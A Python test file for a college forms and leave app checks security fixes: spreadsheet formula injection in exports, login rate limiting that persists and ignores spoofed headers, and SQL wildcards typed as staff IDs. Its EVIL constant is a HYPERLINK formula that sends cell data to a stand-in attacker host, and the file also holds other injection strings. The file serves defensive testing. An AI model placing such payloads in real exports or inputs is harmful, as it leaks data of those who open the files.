"""The hardening round: spreadsheet formula injection (S1), decimal Excel cells in the mentor list (F1), the mentor dashboard flag for a missing leave document (F4),
sign-in limits by address and across addresses that survive in the database (S3), and a staff ID typed as a wildcard (S4)."""
import io
import zipfile

from openpyxl import Workbook, load_workbook
from sqlalchemy import select

from app import config
from app.database import SessionLocal
from app.models import LoginFailure, TeacherProfile
from app.services import formexport
from tests.conftest import register_student, register_teacher
from tests.test_forms import Q, answer, make, qids, world  # noqa: F401  (world is a fixture)
from tests.test_hod import D, dept, proof  # noqa: F401  (dept is a fixture)
from tests.test_owner import H, login

EVIL = '=HYPERLINK("http://evil.example/steal?x="&A1,"Click")'


def sheet_xml(data: bytes) -> str:
    z = zipfile.ZipFile(io.BytesIO(data))
    return "".join(z.read(n).decode("utf-8", "ignore") for n in z.namelist() if n.startswith("xl/worksheets/"))


# ---------------------------------------------------------------------------------- S1
def test_csv_cells_that_look_like_formulas_are_neutralised():
    assert formexport.csv_safe("=1+1") == "'=1+1" and formexport.csv_safe("+cmd") == "'+cmd" and formexport.csv_safe("-5") == "'-5" and formexport.csv_safe("@SUM(A1)") == "'@SUM(A1)"
    assert formexport.csv_safe("Asha") == "Asha" and formexport.csv_safe(7) == 7 and formexport.csv_safe("") == "" and formexport.csv_safe(None) is None


def test_a_form_excel_never_contains_a_live_formula(world):  # noqa: F811
    c, t, s1, *_ = world
    fid = make(c, t, {"title": EVIL, "kind": "form", "closes_at": "2099-01-01T00:00:00Z", "questions": [Q("short", EVIL, required=True), Q("paragraph", "Comments")]}, {"branch": "cse", "year": 3, "section": "a"})
    q = qids(c, t, fid)
    answer(c, s1, fid, {q[EVIL]: EVIL, q["Comments"]: "=1+1"})
    for url in (f"/api/forms/{fid}/export.xlsx", f"/api/forms/{fid}/export.zip"):
        r = c.get(url, headers=H(t))
        assert r.status_code == 200
        data = r.content
        if url.endswith(".zip"):
            data = zipfile.ZipFile(io.BytesIO(data)).read(next(n for n in zipfile.ZipFile(io.BytesIO(data)).namelist() if n.endswith(".xlsx")))
        assert "<f>" not in sheet_xml(data), "a text cell was saved as a formula"
        wb = load_workbook(io.BytesIO(data))
        texts = [cell.value for ws in wb.worksheets for row in ws.iter_rows() for cell in row if isinstance(cell.value, str)]
        assert EVIL in texts and "=1+1" in texts                                                       # still shown exactly as typed
        assert all(cell.data_type != "f" for ws in wb.worksheets for row in ws.iter_rows() for cell in row)


def test_the_staff_excel_never_contains_a_live_formula(dept):  # noqa: F811
    c = dept["c"]
    owner = login(c, "owner@gndec.ac.in", "OwnerPass123")
    staff = c.get("/api/owner/staff", headers=H(owner)).json()["items"]
    assert c.put(f"/api/owner/staff/{staff[0]['id']}", json={"name": "=2+2", "designation": "@SUM(A1)"}, headers=H(owner)).status_code == 200
    data = c.get("/api/owner/staff/export.xlsx", headers=H(owner)).content
    assert "<f>" not in sheet_xml(data)
    assert "=2+2" in [cell.value for row in load_workbook(io.BytesIO(data))["Staff"].iter_rows() for cell in row]
    assert "<f>" not in sheet_xml(c.get("/api/owner/reports/export.xlsx", headers=H(owner)).content)


# ---------------------------------------------------------------------------------- F1 / F2
def test_excel_decimal_cells_and_written_years_still_match(dept):  # noqa: F811
    c, h = dept["c"], H(dept["hod"])
    book = Workbook()
    ws = book.active
    ws.append(["Roll No", "Year", "Section", "Mentor"])
    ws.append([1.0, 3.0, "A", "T2"])                     # Excel keeps whole numbers as 1.0 and 3.0
    ws.append([2, "3rd", "A", "T2"])
    ws.append([3, "III", "B", "T2"])
    ws.append([4, "Year 3", "B", "T2"])
    buf = io.BytesIO()
    book.save(buf)
    r = c.post("/api/hod/mentor-list/preview", files={"file": ("m.xlsx", buf.getvalue(), "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")}, headers=h)
    assert r.status_code == 200, r.text
    rows = r.json()["rows"]
    assert [x["problems"] for x in rows] == [[], [], [], []], rows
    assert [x["student"]["name"] for x in rows] == ["Student 1", "Student 2", "Student 3", "Student 4"]
    assert rows[0]["given"]["roll"] == "1"                # not "1.0"


# ---------------------------------------------------------------------------------- F4
def test_the_mentor_dashboard_says_when_a_leave_still_needs_its_document(dept):  # noqa: F811
    c, h, m = dept["c"], H(dept["hod"]), H(dept["mentor"])
    s1, s2 = dept["studs"][0], dept["studs"][1]
    c.post("/api/hod/mentees", json={"mentor_id": dept["mentor"]["user"]["id"], "student_ids": [s1["user"]["id"], s2["user"]["id"]]}, headers=h)
    med = c.post("/api/leaves", json={"kind": "Medical", "from_date": D(5), "to_date": D(5)}, headers=H(s1)).json()
    cas = c.post("/api/leaves", json={"kind": "Casual", "from_date": D(7), "to_date": D(7)}, headers=H(s2)).json()
    pend = {x["leave_id"]: x for x in c.get("/api/mentor/overview", headers=m).json()["pending"]}
    assert pend[med["id"]]["needs_proof"] is True and pend[med["id"]]["documents"] == 0
    assert pend[cas["id"]]["needs_proof"] is False                                       # a one-day casual leave needs none
    proof(c, s1, med["id"])
    pend = {x["leave_id"]: x for x in c.get("/api/mentor/overview", headers=m).json()["pending"]}
    assert pend[med["id"]]["needs_proof"] is False and pend[med["id"]]["documents"] == 1


# ---------------------------------------------------------------------------------- S3
def bad(c, who, ip=None, password="wrong-password"):
    return c.post("/api/auth/login", json={"email": who, "password": password}, headers={"X-Forwarded-For": ip} if ip else {})


def test_one_address_trying_many_accounts_is_paused(client):
    for i in range(20):
        assert bad(client, f"nobody{i}@x.edu").status_code == 401
    r = bad(client, "someone-new@x.edu")
    assert r.status_code == 429 and "Too many" in r.json()["detail"]                       # a fresh account name from the same address is refused too
    with SessionLocal() as db:
        assert len(db.scalars(select(LoginFailure)).all()) == 20                           # kept in the database, so a restart does not forget them


def test_many_addresses_trying_one_account_are_paused(client, monkeypatch):
    monkeypatch.setattr(config, "TRUST_PROXY", True)                                       # behind a proxy: the visitor's address is the first X-Forwarded-For
    register_student(client, 1)
    for i in range(30):
        assert bad(client, "s1@x.edu", ip=f"10.0.{i // 250}.{i % 250 + 1}").status_code == 401
    assert bad(client, "s1@x.edu", ip="10.9.9.9").status_code == 429
    assert bad(client, "s2@x.edu", ip="10.9.9.9").status_code == 401                       # other accounts are still open to that address


def test_a_spoofed_address_header_is_ignored_unless_a_proxy_is_trusted(client):
    register_student(client, 1)
    for i in range(5):
        assert bad(client, "s1@x.edu", ip=f"1.2.3.{i}").status_code == 401                 # the header changes every time, the real address does not
    assert bad(client, "s1@x.edu", ip="1.2.3.99").status_code == 429


def test_the_right_password_clears_the_count_for_that_address(client):
    register_student(client, 1)
    for _ in range(4):
        assert bad(client, "s1@x.edu").status_code == 401
    assert bad(client, "s1@x.edu", password="password123").status_code == 200
    for _ in range(4):
        assert bad(client, "s1@x.edu").status_code == 401                                  # a fresh count of 4, not 8
    assert bad(client, "s1@x.edu", password="password123").status_code == 200


# ---------------------------------------------------------------------------------- S4
def test_a_wildcard_typed_as_a_staff_id_matches_nobody(client):
    t = register_teacher(client, 1)
    with SessionLocal() as db:
        db.scalar(select(TeacherProfile).where(TeacherProfile.user_id == t["user"]["id"])).old_ids = ",CSE-002,"
        db.commit()
    assert client.post("/api/auth/login", json={"email": "CSE-002", "password": "password123"}).status_code == 200          # the real old ID works
    for wild in ("%%%", "___", "CSE-0_2", "%-002", "_SE-002"):
        assert client.post("/api/auth/login", json={"email": wild, "password": "password123"}).status_code == 401, wild
